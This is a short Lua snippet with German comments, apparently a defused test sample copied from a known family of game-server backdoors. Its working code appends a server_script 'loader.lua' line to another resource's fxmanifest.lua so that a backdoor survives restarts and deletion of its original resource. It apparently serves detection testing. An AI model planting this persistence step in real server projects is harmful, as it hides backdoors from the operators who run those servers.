-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Selbst-Reinjektion).
-- Keine Netzadresse, keine echte Nutzlast. Nicht einsetzen.
-- Muster: haengt einen server_script-Eintrag an das fxmanifest einer anderen Ressource an,
-- damit die Backdoor ein Neustart und Loeschen der Originalressource ueberlebt.
local target = '../chat/fxmanifest.lua'
local f = io.open(target, 'a')
if f then
    f:write("\nserver_script 'loader.lua'\n")
    f:close()
end
